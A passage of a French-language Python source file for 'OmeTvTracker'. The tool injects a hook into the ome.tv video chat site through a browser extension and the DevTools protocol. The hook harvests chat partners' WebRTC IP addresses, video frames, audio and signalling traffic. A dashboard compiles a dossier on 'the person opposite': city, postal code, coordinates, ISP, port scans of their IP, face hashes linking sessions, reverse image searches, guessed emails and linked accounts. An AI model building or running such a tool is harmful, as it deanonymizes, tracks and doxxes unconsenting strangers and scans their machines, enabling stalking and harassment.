      <div class="row" style="margin-top:6px"><button onclick="checkEmail()">Verifier l'email</button></div>
      <pre id="osintout" class="mono"></pre>
    </div>
    <div class="card">
      <h2>Enrichir une IP</h2>
      <input id="ip" placeholder="1.2.3.4" onkeydown="if(event.key==='Enter')enrich()">
      <div class="row" style="margin-top:6px"><button onclick="enrich()">Enrichir + ports</button></div>
      <pre id="ipout" class="mono"></pre>
    </div>
    <div class="card">
      <h2>Rapport</h2>
      <pre id="report" class="mono">-</pre>
    </div>
  </aside>
</main>
<script>
function esc(s){return String(s==null?"":s).replace(/[&<>"]/g,function(c){return {"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"}[c]})}
function api(p,b){return fetch(p,{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(b||{})}).then(r=>r.json())}
function copyHook(){fetch("/hook.js").then(r=>r.text()).then(t=>{navigator.clipboard.writeText(t);alert("Hook copie ("+t.length+" octets). Colle-le dans la console de ome.tv.")})}
function autoAction(a){api("/api/autoinject",{action:a}).then(r=>{tick()})}
function launchChrome(){document.getElementById("auto").textContent="lancement...";api("/api/autoinject",{action:"launch"}).then(r=>{tick()})}
function recon(){api("/api/recon").then(r=>{document.getElementById("report").textContent=JSON.stringify(r,null,1).slice(0,3000)})}
function exportReport(){api("/api/export").then(r=>{document.getElementById("report").textContent=(r.path||r.error)})}
function exportHtml(){api("/api/export/html").then(r=>{document.getElementById("report").textContent=(r.path||r.error);if(r.url)window.open(r.url,"_blank")})}
function analyzeSdp(){api("/api/sdp",{sdp:document.getElementById("sdp").value}).then(r=>{document.getElementById("sdpout").textContent=JSON.stringify(r,null,1).slice(0,4000)})}
function enumUser(){var u=document.getElementById("uname").value.trim();if(!u)return;
 document.getElementById("osintout").textContent="scan...";
 api("/api/osint/username",{username:u}).then(r=>{document.getElementById("osintout").textContent=r.results?r.results.map(x=>(x.verdict==="present"?"[+] ":x.verdict==="absent"?"[-] ":"[?] ")+x.site+"  "+x.url).join("\n"):JSON.stringify(r)})}
function checkEmail(){var e=document.getElementById("eml").value.trim();if(!e)return;
 api("/api/osint/email",{email:e}).then(r=>{document.getElementById("osintout").textContent=JSON.stringify(r,null,1)})}
function enrich(){var ip=document.getElementById("ip").value.trim();if(!ip)return;
 document.getElementById("ipout").textContent="requetes RDAP + BGP + multi-geo + ports ...";
 api("/api/enrich",{ip:ip,deep:true}).then(r=>{document.getElementById("ipout").textContent=JSON.stringify(r,null,1)})}
function reverseFile(name){
 document.getElementById("ipout").textContent="reverse "+name+" ...";
 api("/api/reverse",{file:name}).then(r=>{
   var lines=(r.engines||[]).map(e=>e.engine+": "+(e.url||("[erreur] "+e.error)));
   document.getElementById("ipout").textContent=lines.join("\n");
   var hit=(r.engines||[]).filter(e=>e.url)[0];
   if(hit) window.open(hit.url,"_blank");
 })}

function row(k,v){if(v===null||v===undefined||v===""||v==="None")return "";return '<div class="k">'+esc(k)+'</div><div>'+esc(v)+'</div>'}

function render(st){
  document.getElementById("selfip").textContent=st.self_ip||"inconnue";
  document.getElementById("ns").textContent=st.counts.sessions;
  document.getElementById("nf").textContent=st.counts.frames;
  var a=st.autoinject||{};
  document.getElementById("auto").textContent=(a.enabled?"ON":"OFF")+" "+((a.pages||0)+"pg");
  var ast=document.getElementById("autostat");
  if(ast){ast.innerHTML='<div class="k">etat</div><div class="'+(a.enabled?"ok":"no")+'">'+(a.enabled?"actif":"inactif")+'</div>'
    +'<div class="k">navigateur</div><div>'+esc(a.browser||"non detecte")+'</div>'
    +'<div class="k">port debug</div><div>'+esc(a.debug_port||"")+'</div>'
    +'<div class="k">pages ome.tv</div><div>'+esc(a.pages||0)+'</div>'
    +'<div class="k">sockets cdp</div><div>'+esc(a.attached||0)+'</div>'
    +'<div class="k">canal</div><div class="'+(a.attached?"ok":"")+'">'+(a.attached?"binding CDP":"aucun")+'</div>'
    +'<div class="k">derniere action</div><div>'+esc(a.last||"-")+'</div>'
    +'<div class="k">erreur</div><div class="no">'+esc(a.error||"-")+'</div>';}
  var host=document.getElementById("sessions");
  var ids=Object.keys(st.sessions).filter(function(id){
    var s=st.sessions[id],d=s.dossier||{};
    return (d.connections||[]).length>0||(d.frames||[]).length>0;
  });
  if(!ids.length){host.innerHTML='<pre class="mono">En attente d un match.</pre>';}
  else{
    host.innerHTML=ids.slice(-4).reverse().map(function(id){
      var s=st.sessions[id],d=s.dossier||{};
      var best=d.best_frame?'<a href="/frames/'+esc(d.best_frame)+'" target="_blank"><img class="best" src="/frames/'+esc(d.best_frame)+'"></a>'
        :'<div class="mono" style="width:230px">pas encore de frame nette</div>';
      var conns=(d.connections||[]).map(function(c){
        var piv=(c.pivots||[]).map(function(l){return '<a href="'+esc(l.url)+'" target="_blank">'+esc(l.name)+'</a>'}).join(" · ");
        return '<div class="peerbox"><div class="ip">'+esc(c.ip)+'</div><div class="grid2">'
          +row("pays",c.country)+row("region",c.region)+row("ville",c.city)
          +row("code postal",c.zip)+row("coords",(c.coords&&c.coords[0]!=null)?c.coords[0]+", "+c.coords[1]:"")
          +row("FAI",c.isp)+row("organisme",c.org)+row("AS",c["as"])
          +row("proprietaire AS",c.as_holder)+row("bloc",c.netblock)+row("netname",c.netname)
          +row("fuseau",c.timezone)+row("heure chez lui",c.local_time?(c.local_time.time||"")+" ("+esc(c.local_time.method)+")":"")
          +row("rDNS",c.rdns)
          +row("mobile",c.mobile===true?"oui":(c.mobile===false?"non":""))
          +row("proxy",c.proxy===true?"oui (VPN probable)":(c.proxy===false?"non":""))
          +row("hebergeur",c.hosting===true?"oui (datacenter)":"")
          +'</div><div class="pl">'+piv+'</div></div>';
      }).join("");
      var emails=(d.emails||[]).map(function(e){
        return '<div class="emailrow"><span>'+esc(e.email)+'</span>'
          +'<span><span class="badge '+(e.confidence==="directe"?"directe":"faible")+'">'+esc(e.confidence)+'</span> '+esc(e.kind)+'</span></div>';
      }).join("");
      var emailblock=emails||'<div class="mono">aucun contact reseau encore. l enquete WHOIS tourne en fond.</div>';
      var matches=(d.people_matches||[]).map(function(m){
        return '<div class="emailrow"><span>'+esc(m.session)+' le '+esc(m.when)+'</span>'
          +'<span><span class="badge">'+esc(m.verdict)+' · distance '+esc(m.distance)+'</span></span></div>';
      }).join("");
      var revs=(d.reverse||[]).map(function(r){
        return (r.engines||[]).map(function(e){
          return e.url?'<a href="'+esc(e.url)+'" target="_blank">'+esc(e.engine)+'</a>':'';
        }).filter(Boolean).join(" · ");
      }).filter(Boolean).join(" · ");
      var conf=d.confidence||{};
      var confblock=Object.keys(conf).map(function(k){
        return '<div class="k">'+esc(k.replace(/_/g," "))+'</div><div>'+esc(conf[k])+'</div>';
      }).join("");
      var frames=(d.frames||[]).map(function(f){return '<a href="/frames/'+esc(f)+'" target="_blank"><img src="/frames/'+esc(f)+'"></a>'}).join("");
      return '<div class="card" style="margin-bottom:10px">'
        +'<div class="cardhead"><b class="acc">PERSONNE EN FACE</b> <span class="pill">'+esc(id)+'</span>'
        +'<span class="pill">vu le '+esc((d.first_seen||"").split("T")[0])+'</span>'
        +'<span class="tag">'+esc(d.last_seen||"")+'</span></div>'
        +'<div class="dossier">'
          +'<div>'+best
            +(d.dhash?'<div class="mono" style="margin-top:4px">empreinte visage '+esc(d.dhash)+'</div>':'')
            +(revs?'<div class="pl">reverse : '+revs+'</div>':'')
            +(matches?'<div style="margin-top:8px"><b class="acc">MEME PERSONNE</b>'+matches+'</div>':'')
          +'</div>'
          +'<div>'
            +'<div class="grid2">'
              +row("chemin",d.path_label)
              +row("type de client",d.client)
              +row("codecs",(d.codecs||[]).join(", "))
              +row("video",d.video?(d.video.width+"x"+d.video.height+" @ "+(d.video.fps||0)+" fps"):"")
              +row("empreinte session",d.fingerprint)
            +'</div>'
            +'<div style="margin-top:8px"><b class="acc">CONTACTS RELIES A SA CONNEXION</b>'+emailblock+'</div>'
            +(function(){
              var idr=d.identity_report||{},idv=d.identity||{};
              var plats=(d.platforms||[]).map(function(p){
                return '<a href="'+esc(p.url)+'" target="_blank">'+esc(p.site)+'</a>'}).join(" · ");
              return '<div class="idbox" style="margin-top:10px"><b class="acc">IDENTITE CONNUE — LA CHAINE NOM -> COMPTE</b>'
                +'<div class="row" style="margin-top:4px">'
                +'<input id="f-'+esc(id)+'" placeholder="prenom" value="'+esc(idv.first||"")+'" style="width:110px">'
                +'<input id="l-'+esc(id)+'" placeholder="nom" value="'+esc(idv.last||"")+'" style="width:110px">'
                +'<input id="p-'+esc(id)+'" placeholder="pseudo" value="'+esc(idv.pseudo||"")+'" style="width:130px">'
                +'<button style="padding:2px 8px;font-size:11px" onclick="setIdentity(\''+esc(id)+'\')">chercher</button>'
                +'</div>'
                +(idr.summary?('<div class="mono" style="margin-top:4px">plateformes '
                    +(idr.summary.plateformes_presentes||0)+' · candidats email '
                    +(idr.summary.candidats||0)+' · avatars existants '
                    +(idr.summary.verifiees_gravatar||0)+(idr.pending?' · enquete en cours':'')+'</div>'):'')
                +(plats?'<div class="pl">'+plats+'</div>':'')
                +'</div>';
            })()
            +'<div style="margin-top:8px" class="techonly"><b class="acc">CERTITUDE</b><div class="grid2">'+confblock+'</div></div>'
          +'</div>'
        +'</div>'
        +(conns?'<div style="margin-top:8px">'+conns+'</div>':'')
        +(frames?'<div class="frames" style="margin-top:8px">'+frames+'</div>':'')
        +'</div>';
    }).join("");
  }
  document.getElementById("frames").innerHTML=(st.frames||[]).map(function(f){
    return '<a href="/frames/'+esc(f.file)+'" target="_blank"><img src="/frames/'+esc(f.file)+'" title="'+esc(f.ts)+'"></a>'}).join("");
}
function renderSignals(sig){
  var host=document.getElementById("signals");
  if(!host)return;
  var ws=Object.keys(sig.ws||{});
  if(!ws.length&&!Object.keys(sig.keys||{}).length){
    host.innerHTML='<pre class="mono">aucune frame de signalisation encore. le hook capture tout par CDP Network.</pre>';
    return;
  }
  var out='<div class="grid2">'
    +row("octets recus",sig.bytes_in?sig.bytes_in+" o":"")+row("octets envoyes",sig.bytes_out?sig.bytes_out+" o":"")
    +row("requetes",sig.requests||"")+row("frames total",sig.total_frames||"")
    +'</div>';
  if(ws.length){
    out+='<div style="margin-top:8px"><b class="acc">ENDPOINTS WEBSOCKET</b></div><table><tr><th>url</th><th>frames</th><th>statut</th></tr>'
      +ws.map(function(u){var m=sig.ws[u];var st=((m.response||{}).status||(m.request||{}).status||"-");
        return '<tr><td class="mono">'+esc(u)+'</td><td>'+esc(m.frames||0)+'</td><td class="'+(st==101?"ok":"")+'">'+esc(st)+'</td></tr>'}).join("")
      +'</table>';
  }
  var keys=Object.keys(sig.keys||{});
  if(keys.length){
    out+='<div style="margin-top:8px"><b class="acc">CHAMPS EXTRAITS DE LA SIGNALISATION</b></div><table>'
      +keys.sort().map(function(k){var v=(sig.keys[k]||[]).slice(0,4).join(" | ");
        return '<tr><td class="k">'+esc(k)+'</td><td class="mono">'+esc(v)+'</td></tr>'}).join("")
      +'</table>';
  }
  var hosts=Object.keys(sig.hosts||{});
  if(hosts.length){
    hosts.sort(function(a,b){return sig.hosts[b].count-sig.hosts[a].count});
    out+='<div style="margin-top:8px"><b class="acc">HOTES CONTACTES</b></div><table>'
      +hosts.slice(0,16).map(function(h){var m=sig.hosts[h];
        return '<tr><td class="mono">'+esc(h)+'</td><td>'+esc(m.count)+'</td></tr>'}).join("")
      +'</table>';
  }
  var fr=(sig.frames||[]).slice(-14).reverse();
  if(fr.length){
    out+='<div style="margin-top:8px"><b class="acc">FLUX (dernieres frames)</b></div><table><tr><th>sens</th><th>taille</th><th>entropie</th><th>contenu</th></tr>'
      +fr.map(function(f){return '<tr><td class="'+(f.dir==="in"?"ok":"")+'">'+esc(f.dir)+'</td><td>'+esc(f.size)+'</td><td>'+esc(f.entropy||"-")+'</td><td class="mono">'+esc((f.preview||"").slice(0,90))+'</td></tr>'}).join("")
      +'</table>';
  }
  host.innerHTML=out;
}
var _sigBusy=false;
function setIdentity(id){
  var g=function(p){var e=document.getElementById(p+'-'+id);return e?e.value:""};
  var body={session:id,first:g("f"),last:g("l"),pseudo:g("p")};
  if(!body.first&&!body.last&&!body.pseudo)return;
  fetch("/api/identity",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify(body)})
    .then(function(){tick()});
}
function tickSig(){
  if(_sigBusy)return; _sigBusy=true;
  fetch("/api/signals").then(r=>r.json()).then(function(s){renderSignals(s);_sigBusy=false}).catch(function(){_sigBusy=false});
}
function tick(){fetch("/api/state").then(r=>r.json()).then(render).catch(()=>{});tickSig()}
tick();setInterval(tick,2500);
</script></body></html>
"""

# --------------------------------------------------------------------------- #
#  HTTP
# --------------------------------------------------------------------------- #


class Handler(http.server.BaseHTTPRequestHandler):
    server_version = "OmeTvTracker/" + VERSION
    protocol_version = "HTTP/1.1"

    def log_message(self, fmt, *args):
        if os.environ.get("OMETV_VERBOSE"):
            sys.stderr.write("[http] %s\n" % (fmt % args))

    def _cors(self):
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Headers", "Content-Type")
        self.send_header("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
        self.send_header("Access-Control-Allow-Private-Network", "true")

    def _send(self, code, body, ctype="application/json; charset=utf-8", extra=None):
        if isinstance(body, (dict, list)):
            body = json.dumps(body, ensure_ascii=False).encode("utf-8")
        elif isinstance(body, str):
            body = body.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self._cors()
        if extra:
            for key, val in extra.items():
                self.send_header(key, val)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _body(self):
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            return {}
        if length <= 0:
            return {}
        if length > 40_000_000:
            return {}
        raw = self.rfile.read(length)
        try:
            return json.loads(raw.decode("utf-8", "replace"))
        except ValueError:
            return {}

    def do_OPTIONS(self):
        self.send_response(204)
        self._cors()
        self.send_header("Content-Length", "0")
        self.end_headers()

    def do_GET(self):
        path = urllib.parse.urlparse(self.path)
        route = path.path
        if route in ("/", "/index.html"):
            return self._send(200, HTML, "text/html; charset=utf-8")
        if route == "/hook.js":
            host = self.headers.get("Host") or ("127.0.0.1:%d" % DEFAULT_PORT)
            return self._send(200, hook_js("http://" + host),
                              "application/javascript; charset=utf-8")
        if route == "/api/state":
            return self._send(200, STORE.snapshot())
        if route == "/api/signals":
            return self._send(200, SIGNALS.snapshot())
        if route == "/api/plain":
            return self._send(200, PLAIN.snapshot())
        if route == "/api/intel":
            query = urllib.parse.parse_qs(path.query)
            ip = (query.get("ip") or [""])[0].strip()
            if not valid_ip(ip):
                return self._send(400, {"error": "ip invalide"})
            return self._send(200, ip_intel(ip, deep=bool(query.get("deep"))))
        if route.startswith("/frames/"):
            name = os.path.basename(route[len("/frames/"):])
            full = os.path.join(DIRS["frames"], name)
            if os.path.isfile(full):
                with open(full, "rb") as fh:
                    return self._send(200, fh.read(), "image/png")
            return self._send(404, {"error": "introuvable"})
        if route.startswith("/audio/"):
            name = os.path.basename(route[len("/audio/"):])
            full = os.path.join(DIRS["audio"], name)
            if os.path.isfile(full):
                with open(full, "rb") as fh:
                    return self._send(200, fh.read(), "audio/webm")
            return self._send(404, {"error": "introuvable"})
        if route.startswith("/reports/"):
            name = os.path.basename(route[len("/reports/"):])
            full = os.path.join(DIRS["reports"], name)
            if os.path.isfile(full):
                ctype = "text/html; charset=utf-8" if name.endswith(".html") else (
                    "application/json; charset=utf-8" if name.endswith(".json")
                    else "text/markdown; charset=utf-8")
                with open(full, "rb") as fh:
                    return self._send(200, fh.read(), ctype)
            return self._send(404, {"error": "introuvable"})
        if route == "/health":
            return self._send(200, {"ok": True, "version": VERSION})
        return self._send(404, {"error": "route inconnue"})

    def do_POST(self):
        route = urllib.parse.urlparse(self.path).path
        payload = self._body()

        if route in ("/api/harvest", "/api/frame", "/api/audio", "/api/plain"):
            return self._send(200, route_hook(route, payload))

        if route == "/api/enrich":
            ip = str(payload.get("ip") or "").strip()
            if not valid_ip(ip):
                return self._send(400, {"error": "ip invalide"})
            if payload.get("deep"):
                return self._send(200, ip_intel(ip, deep=True))
            geo = GEO.lookup(ip, force=True)
            geo["pivots"] = build_pivots(ip)
            if payload.get("scan") and not is_private_ip(ip):
                geo["open_ports"] = port_scan(ip)
            return self._send(200, geo)

        if route == "/api/sdp":
            sdp = str(payload.get("sdp") or "")
            cands = parse_sdp(sdp, payload.get("origin") or "remote")
            ips = sorted({c["ip"] for c in cands if c.get("ip")})
            return self._send(200, {
                "candidates": cands,
                "ips": ips,
                "geo": {ip: GEO.lookup(ip) for ip in ips if not is_private_ip(ip)},
                "fingerprint": session_fingerprint(cands),
            })

        if route == "/api/identity":
            return self._send(200, STORE.set_identity(
                payload.get("session") or "default",
                payload.get("first"), payload.get("last"), payload.get("pseudo")))

        if route == "/api/osint/username":
            return self._send(200, username_enum(str(payload.get("username") or "")))

        if route == "/api/osint/email":
            return self._send(200, email_check(str(payload.get("email") or "")))

        if route == "/api/osint/permutations":
            return self._send(200, email_permutations(
                str(payload.get("first") or ""), str(payload.get("last") or ""),
                payload.get("domains")))

        if route == "/api/osint/phone":
            return self._send(200, phone_pivots(str(payload.get("number") or "")))

        if route == "/api/reverse":
            name = os.path.basename(str(payload.get("file") or ""))
            full = os.path.join(DIRS["frames"], name)
            if not os.path.isfile(full):
                return self._send(404, {"error": "frame introuvable"})
            return self._send(200, reverse_image(full))

        if route == "/api/recon":
            return self._send(200, run_recon())

        if route == "/api/export":
            return self._send(200, {"path": STORE.report_markdown()})

        if route == "/api/export/html":
            return self._send(200, {"path": STORE.report_html(),
                                    "url": "/reports/" + os.path.basename(STORE.report_html())})

        if route == "/api/export/json":
            return self._send(200, {"path": STORE.report_json()})

        if route == "/api/ports":
            ip = str(payload.get("ip") or "")
            if not valid_ip(ip):
                return self._send(400, {"error": "ip invalide"})
            return self._send(200, {"ip": ip, "open": port_scan(ip)})

        if route == "/api/autoinject":
            action = str(payload.get("action") or "status")
            if action == "start":
                AUTO.start()
                return self._send(200, AUTO.status_json())
            if action == "stop":
                AUTO.stop()
                return self._send(200, AUTO.status_json())
            if action == "launch":
                AUTO.start()
                return self._send(200, AUTO.launch(payload.get("url") or "https://ome.tv/"))
            if action == "inject":
                AUTO.cycle()
                return self._send(200, AUTO.status_json())
            return self._send(200, AUTO.status_json())

        if route == "/api/purge":
            with STORE.lock:
                STORE.sessions, STORE.frames = {}, []
                STORE.audio = []
                STORE.notes = []
                STORE.save()
            SIGNALS.reset()
            return self._send(200, {"ok": True})

        return self._send(404, {"error": "route inconnue"})


def serve(port, open_browser=True, auto=True):
    for attempt in range(12):
        try:
            httpd = http.server.ThreadingHTTPServer(("127.0.0.1", port + attempt), Handler)
            httpd.daemon_threads = True
            break
        except OSError:
            continue
    else:
        print("[!] aucun port libre entre %d et %d" % (port, port + 12))
        return 1
    real = port if attempt == 0 else port + attempt
    url = "http://127.0.0.1:%d" % real
    AUTO.set_port(real)
    print(BANNER % {"url": url, "root": ROOT,
                    "auto": "ON (extension + CDP 9222)" if auto else "OFF"})
    threading.Thread(target=GEO.discover_self_ip, daemon=True).start()
    if auto:
        AUTO.start()
    if open_browser:
        threading.Timer(0.8, lambda: webbrowser.open(url)).start()
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\n[=] arret")
        AUTO.stop()
    return 0


BANNER = r"""
  ___  __  __ ___ _____   _
 / _ \|  \/  | __|_   _| | |  ___ __ _
| (_) | |\/| | _|  | |   | |_/ _ \ _` |
 \___/|_|  |_|___| |_|   |_|\___/\__, |
   TRACKER v""" + VERSION + r"""                |___/
  ------------------------------------------------
  UI        : %(url)s
  Data      : %(root)s
  Hook      : %(url)s/hook.js
  Auto      : %(auto)s
  ------------------------------------------------
  le navigateur OmeTv s'ouvre tout seul, hook deja injecte
"""

# --------------------------------------------------------------------------- #
#  Selftest
# --------------------------------------------------------------------------- #

SAMPLE_SDP = """v=0
o=- 4611731400430051336 2 IN IP4 127.0.0.1
s=-
t=0 0
a=group:BUNDLE 0
m=audio 9 UDP/TLS/RTP/SAVPF 111
c=IN IP4 0.0.0.0
a=candidate:1467250027 1 udp 2122260223 192.168.1.42 51234 typ host generation 0
a=candidate:435653019 1 udp 1686052607 81.57.44.19 51234 typ srflx raddr 192.168.1.42 rport 51234 generation 0
a=candidate:324621636 1 udp 41885439 51.75.33.7 3478 typ relay raddr 51.75.33.7 rport 3478 generation 0
a=candidate:1234 1 udp 1518280447 8a2f1b3c-1d2e-4f5a-9b0c-abcdef123456.local 61234 typ host generation 0
"""


def selftest():
    ok = True
    cands = parse_sdp(SAMPLE_SDP, "remote")
    scopes = sorted({c.get("scope") for c in cands if c.get("scope")})
    print("[1] SDP -> %d candidats, scopes=%s" % (len(cands), scopes))
    wan = [c for c in cands if c.get("scope") == "wan"]
    ok &= any(c["address"] == "81.57.44.19" for c in wan)
    ok &= any(c.get("related_address") == "192.168.1.42" for c in cands)
    ok &= any(c.get("scope") == "mdns" for c in cands)
    print("[2] extraction srflx/relay/mdns -> %s" % ("ok" if ok else "ECHEC"))

    pkt, txid = stun_binding_request()
    assert len(pkt) == 20 and pkt[:2] == b"\x00\x01"
    ip_p = socket.inet_pton(socket.AF_INET, "203.0.113.9")
    xored = bytes(a ^ b for a, b in zip(ip_p, struct.pack("!I", STUN_MAGIC)))
    xport = 5555 ^ (STUN_MAGIC >> 16)
    attr = bytes([0, 0x20, 0, 8, 0x01, 0x01]) + struct.pack("!H", xport) + xored
    body = attr
    response = struct.pack("!HHI", 0x0101, len(body), STUN_MAGIC) + txid + body
    parsed = stun_parse(response, txid)
    got = parsed.get("attributes", {}).get("XOR-MAPPED-ADDRESS", {})
    stun_ok = got.get("ip") == "203.0.113.9" and got.get("port") == 5555
    print("[3] decode STUN XOR-MAPPED -> %s (%s:%s)" % (
        "ok" if stun_ok else "ECHEC", got.get("ip"), got.get("port")))
    ok &= stun_ok

    fp = session_fingerprint(cands)
    print("[4] empreinte session -> %s" % fp)
    ok &= bool(fp and len(fp) == 16)

    perms = email_permutations("Jean", "Dupont", ["gmail.com"])
    print("[5] permutations email -> %d" % perms["count"])
    ok &= perms["count"] > 5

    print("[6] hook JS -> %d octets, UI -> %d octets" % (len(HOOK_JS), len(HTML)))
    ok &= "RTCPeerConnection" in HOOK_JS and len(HTML) > 5000

    hook = hook_js("http://127.0.0.1:8765")
    dispatch_ok = ("__ometv_tracker__" in hook and "CustomEvent" in hook
                   and "8765" in hook and "RTCPeerConnection" in hook
                   and "__omeTvTrackerSend" in hook)
    print("[7] hook: binding + pont CustomEvent -> %s" % ("ok" if dispatch_ok else "ECHEC"))
    ok &= dispatch_ok

    ext = write_extension(8765)
    manifest = load_json(os.path.join(ext, "manifest.json"), {})
    scripts = manifest.get("content_scripts") or []
    ext_ok = (os.path.isfile(os.path.join(ext, "hook.js"))
              and os.path.isfile(os.path.join(ext, "bridge.js"))
              and manifest.get("manifest_version") == 3
              and any(s.get("world") == "MAIN" for s in scripts)
              and "__ometv_tracker__" in open(os.path.join(ext, "bridge.js"),
                                              encoding="utf-8").read())
    print("[8] extension MV3 world=MAIN -> %s (%s)" % (
        "ok" if ext_ok else "ECHEC", ext))
    ok &= ext_ok

    stub = WSClient.__new__(WSClient)
    payload = b'{"id":1,"method":"Page.enable"}'
    frame = stub._frame(0x1, payload)
    mask = frame[2:6]
    unmasked = bytes(b ^ mask[i % 4] for i, b in enumerate(frame[6:]))
    ws_ok = frame[0] == 0x81 and (frame[1] & 0x80) == 0x80 and unmasked == payload
    print("[9] trame WebSocket CDP -> %s" % ("ok" if ws_ok else "ECHEC"))
    ok &= ws_ok

    profile = {}
    fake = {
        "pair": {"remoteCandidateId": "R1", "currentRoundTripTime": 0.042,
                 "bytesReceived": 123456, "availableOutgoingBitrate": 900000},
        "candidates": {"R1": {"kind": "remote-candidate", "address": "203.0.113.9",
                              "port": 51234, "protocol": "udp",
                              "candidateType": "srflx"}},
        "remoteInbound": [{"roundTripTime": 0.043, "fractionLost": 0.004,
                           "jitter": 0.003, "codecId": "C1"}],
        "inbound": [{"kind": "video", "frameWidth": 960, "frameHeight": 540,
                     "framesPerSecond": 24.0, "codecId": "C1"}],
        "codecs": {"C1": {"mimeType": "video/VP8"}},
        "transport": {"dtlsState": "connected", "dtlsCipher": "TLS_AES_128_GCM_SHA256"},
    }
    STORE._merge_stats(profile, fake)
    stats_ok = bool(profile.get("remote", {}).get("address") == "203.0.113.9"
                    and profile.get("link", {}).get("rtt_ms") == 43.0
                    and profile.get("link", {}).get("loss_pct") == 0.4
                    and profile.get("video", {}).get("width") == 960
                    and "video/VP8" in (profile.get("codecs") or [])
                    and profile.get("client_guess"))
    print("[10] profil pair (stats + geo) -> %s (%s)" % (
        "ok" if stats_ok else "ECHEC",
        "%s / %s ms / %sx%s" % (profile.get("remote", {}).get("candidate_type"),
                                profile.get("link", {}).get("rtt_ms"),
                                profile.get("video", {}).get("width"),
                                profile.get("video", {}).get("height"))))
    ok &= stats_ok

    guess_ok = (infer_client(["video/H264"]) == "Safari / iOS probable"
                and "Chromium" in (infer_client(["video/AV1", "video/VP9"]) or ""))
    print("[11] inference client par codecs -> %s" % ("ok" if guess_ok else "ECHEC"))
    ok &= guess_ok

    print("[12] hook porte pollStats -> %s" % (
        "ok" if "getStats" in HOOK_JS and "pollStats" in HOOK_JS else "ECHEC"))
    ok &= ("pollStats" in HOOK_JS and "getStats" in HOOK_JS)

    def _png(w, h, pixel):
        rows = [b"\x00" + bytes(b for x in range(w) for b in pixel(x, y)) for y in range(h)]
        def chunk(tag, data):
            return (struct.pack(">I", len(data)) + tag + data
                    + struct.pack(">I", zlib.crc32(tag + data) & 0xffffffff))
        return (PNG_SIG + chunk(b"IHDR", struct.pack(">IIBBBBB", w, h, 8, 2, 0, 0, 0))
                + chunk(b"IDAT", zlib.compress(b"".join(rows), 6)) + chunk(b"IEND", b""))

    grad = _png(160, 120, lambda x, y: ((x * 3) % 256, (y * 5) % 256, 120))
    flat = _png(160, 120, lambda x, y: (40, 40, 40))
    sig_a, sig_b = image_signature(grad), image_signature(flat)
    png_ok = (sig_a["width"] == 160 and sig_a["height"] == 120
              and sig_a["dhash"] != "0" * 16 and sig_a["sharpness"] > 0
              and hamming(sig_a["dhash"], sig_b["dhash"]) >= 6)
    print("[13] PNG + dHash -> %s (%s, nettete %.1f)" % (
        "ok" if png_ok else "ECHEC", sig_a["dhash"], sig_a["sharpness"]))
    ok &= bool(png_ok)

    probe = SignalLog()
    probe.add_ws_open("wss://point-of-entry.com/ws", "parser")
    probe.add_ws_handshake("wss://point-of-entry.com/ws",
                           request={"headers": {"Cookie": "x"}},
                           response={"status": 101, "response": {"headers": {}}})
    probe.add_frame("wss://point-of-entry.com/ws", "out", 1,
                    json.dumps({"type": "match", "peerId": "abc123", "country": "FR"}))
    blob = base64.b64encode(bytes(range(48))).decode()
    probe.add_frame("wss://point-of-entry.com/ws", "in", 2, blob)
    snap = probe.snapshot()
    sig_ok = (snap["keys"].get("peerId") == ["abc123"]
              and snap["keys"].get("country") == ["FR"]
              and len(snap["ws"]) == 1
              and any(f.get("binary") for f in snap["frames"]))
    print("[14] capture signalisation -> %s (peerId=%s)" % (
        "ok" if sig_ok else "ECHEC", (snap["keys"].get("peerId") or ["-"])[0]))
    ok &= bool(sig_ok)

    fake_geo = {"country": "IT", "city": "Milano", "isp": "Iliad", "as": "AS1267",
                "lat": 45.46, "lon": 9.19}
    GEO.cache["81.57.44.19"] = fake_geo
    STORE.sessions.setdefault("selftest", {"candidates": [], "token": "x"})
    html_path = STORE.report_html()
    html_ok = os.path.isfile(html_path) and "<h1>OMETV TRACKER" in open(html_path, encoding="utf-8").read()
    print("[15] rapport HTML -> %s (%s)" % ("ok" if html_ok else "ECHEC", os.path.basename(html_path)))
    ok &= bool(html_ok)
    STORE.sessions.pop("selftest", None)

    # dossier personne : la structure que l'UI et les rapports consomment
    probe_sid = "selftest-dossier"
    probe_sess = {
        "created": now_iso(), "updated": now_iso(), "candidates": [], "frames": [],
        "peer_ips": ["81.57.44.19"],
        "peer": {"peer_ips": ["81.57.44.19"], "client_guess": "desktop", "codecs": ["VP8"],
                 "video": {"width": 1280, "height": 720, "fps": 30},
                 "remote": {"candidate_type": "srflx"}},
        "forensics": {"dhash": "000c0c060c0c0000", "best": {"file": "none.png", "score": 7.0}},
    }
    dossier = build_dossier(probe_sid, probe_sess, {probe_sid: probe_sess})
    dossier_ok = (dossier["connections"][0]["ip"] == "81.57.44.19"
                  and dossier["connections"][0]["city"] == "Milano"
                  and dossier["confidence"].get("ip_publique") == "certaine"
                  and "adresse publique" in (dossier.get("path_label") or "")
                  and dossier["emails"] == [])
    print("[16] dossier personne -> %s (%s, %s)" % (
        "ok" if dossier_ok else "ECHEC", dossier["connections"][0].get("city"),
        dossier["path_label"]))
    ok &= bool(dossier_ok)

    tz_ok = (time_at_tz("") is None
             and (local_time("Mars/Olympus", 2.35) or {}).get("method") == "longitude")
    print("[17] heure locale / fuseau -> %s" % ("ok" if tz_ok else "ECHEC"))
    ok &= bool(tz_ok)

    print("\n%s" % ("SELFTEST OK" if ok else "SELFTEST ECHEC"))
    return 0 if ok else 1


# --------------------------------------------------------------------------- #
#  CLI
# --------------------------------------------------------------------------- #


def main(argv=None):
    parser = argparse.ArgumentParser(
        prog="OmeTvTracker",
        description="OmeTv Tracker - OSINT/C-SINT autonome pour sessions OmeTV")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    parser.add_argument("--no-browser", action="store_true")
    parser.add_argument("--no-auto", action="store_true",
                        help="desactive l'injection automatique (extension + CDP)")
    parser.add_argument("--browser", metavar="EXE",
